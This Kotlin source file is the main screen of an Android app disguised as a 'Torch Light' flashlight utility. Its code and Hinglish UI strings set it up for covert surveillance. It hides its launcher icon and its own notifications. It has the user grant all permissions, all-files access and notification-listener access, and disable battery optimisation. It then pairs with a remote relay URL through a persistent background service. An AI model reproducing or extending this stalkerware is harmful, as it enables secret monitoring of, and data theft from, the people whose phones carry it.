package com.flash.torchx

import android.content.Intent
import android.graphics.Color
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.text.InputType
import android.view.Gravity
import android.view.View
import android.view.ViewGroup
import android.widget.*
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity

/**
 * The only screen. Reachable solely through Settings > Apps > Torch Light after the
 * launcher alias is switched off, so it is built in code and styled like a torch utility.
 */
class MainActivity : AppCompatActivity() {

    private lateinit var urlBox: EditText
    private lateinit var codeBox: EditText
    private lateinit var status: TextView
    private lateinit var permLine: TextView
    private lateinit var action: Button

    private val perms = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) { refresh() }

    override fun onCreate(s: Bundle?) {
        super.onCreate(s)
        val _unused = CoreService.alive
        if (Config.launcherHidden) hideTitle()
        ref = this
        buildUi()
        refresh()
    }

    override fun onResume() { super.onResume(); ref = this; refresh() }

    override fun onDestroy() {
        if (ref === this) ref = null
        super.onDestroy()
    }

    private fun hideTitle() { supportActionBar?.hide() }

    private fun dp(v: Int) = (v * resources.displayMetrics.density).toInt()

    private fun buildUi() {
        val scroll = ScrollView(this)
        val col = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(20), dp(28), dp(20), dp(28))
        }
        scroll.addView(col)

        col.addView(TextView(this).apply {
            text = "Torch Light"
            textSize = 24f
            setTextColor(Color.parseColor("#FFC400"))
        })
        col.addView(TextView(this).apply {
            text = "Utility app — setup ke baad launcher icon gayab ho jata hai.\n" +
                    "Batana: Settings > Apps > Torch Light se yahan wapas aa sakte ho."
            textSize = 13f
            setTextColor(Color.parseColor("#AAAAAA"))
            setPadding(0, dp(8), 0, dp(18))
        })

        status = TextView(this).apply {
            textSize = 14f
            setPadding(0, 0, 0, dp(14))
        }
        col.addView(status)

        urlBox = field(col, "Relay URL (https://xyz.onrender.com)", Config.serverUrl,
            InputType.TYPE_TEXT_VARIATION_URI)
        codeBox = field(col, "Pair code", Config.pairCode, InputType.TYPE_CLASS_NUMBER)

        action = Button(this).apply {
            text = "Connect"
            setOnClickListener { onAction() }
        }
        col.addView(action, lp())

        col.addView(gap())

        col.addView(button("Permissions — sab Allow karo") {
            perms.launch(Perm.base)
        })
        col.addView(button("All files access (hidden folder ke liye)") {
            runCatching { Pens.allFiles(this@MainActivity) }
        })
        col.addView(button("Notification access") { Ops.listenerSettings(this) })
        col.addView(button("Apni app ki notifications chhupao") { Ops.notifSettings(this) })
        col.addView(button("Battery saver se bachao (Doze off)") {
            BatteryOpt.ask(this)
        })

        permLine = TextView(this).apply {
            textSize = 12f
            setTextColor(Color.parseColor("#888888"))
            setPadding(0, dp(16), 0, dp(6))
        }
        col.addView(permLine)

        col.addView(gap())

        col.addView(button("Torch ON / OFF") {
            Cam.torch(this, true)
            status.postDelayed({ Cam.torch(this, false) }, 1800)
        })
        col.addView(button("Launcher icon hide karo") {
            Launcher.hide(this)
            toast("Icon hata diya")
            refresh()
        })
        col.addView(button("Launcher icon wapas lao") {
            Launcher.show(this)
            toast("Icon wapas")
            refresh()
        })
        col.addView(button("Disconnect (unpair)") {
            Config.clearPair()
            stopService(Intent(this, CoreService::class.java))
            refresh()
        })

        val info = TextView(this).apply {
            text = "\n${Devices.model} · Android ${Devices.sdk} · id ${Devices.id(this@MainActivity)}"
            textSize = 11f
            setTextColor(Color.parseColor("#666666"))
        }
        col.addView(info)

        setContentView(scroll)
    }

    private fun field(parent: LinearLayout, hint: String, value: String, type: Int): EditText {
        val e = EditText(this).apply {
            this.hint = hint
            setText(value)
            inputType = type
            setSingleLine()
            setTextColor(Color.WHITE)
        }
        parent.addView(e, lp())
        return e
    }

    private fun button(t: String, fn: () -> Unit) = Button(this).apply {
        text = t
        isAllCaps = false
        setOnClickListener { fn() }
        layoutParams = lp()
    }

    private fun gap() = View(this).apply { layoutParams = LinearLayout.LayoutParams(1, dp(10)) }

    private fun lp() = LinearLayout.LayoutParams(
        ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
    ).apply { bottomMargin = dp(6) }

    private fun onAction() {
        val url = urlBox.text.toString().trim().trimEnd('/')
        val code = codeBox.text.toString().trim()
        if (!url.startsWith("http") || code.length < 4) {
            toast("URL aur pair code check karo")
            return
        }
        Config.serverUrl = url
        Config.pairCode = code
        Config.deviceName = Devices.label(this)
        stopService(Intent(this, CoreService::class.java))
        CoreService.start(this)
        Handler(Looper.getMainLooper()).postDelayed({ startService(Intent(this, CoreService::class.java)) }, 900)
        toast("Pair ho gaya, service chalu")
        refresh()
    }

    @Synchronized
    private fun refresh() {
        status.text = when {
            CoreService.state == CoreService.STATE_ONLINE -> "● Connected"
            !Config.paired -> "○ Paired nahi"
            else -> "● Trying…"
        }
        status.setTextColor(
            if (CoreService.state == CoreService.STATE_ONLINE) Color.parseColor("#3DDC84")
            else Color.parseColor("#E5C07B")
        )
        action.text = if (Config.paired) "Update / Reconnect" else "Connect"
        val miss = Perm.missing(this)
        permLine.text = buildString {
            append("Baaki permissions: $miss")
            if (!Devices.allFiles(this@MainActivity)) append(" · all-files OFF")
            if (!Notifs.enabled(this@MainActivity)) append(" · notif listener OFF")
            if (!BatteryOpt.ignored(this@MainActivity)) append(" · doze ON")
            append("\nIcon: ").append(if (Config.launcherHidden) "hidden" else "visible")
        }
    }

    private fun toast(t: String) = Toast.makeText(this, t, Toast.LENGTH_SHORT).show()

    companion object {
        @Volatile private var ref: MainActivity? = null

        fun refresh() { runOnUiThread { ref?.refresh() } }

        fun push(item: org.json.JSONObject) { }
    }
}
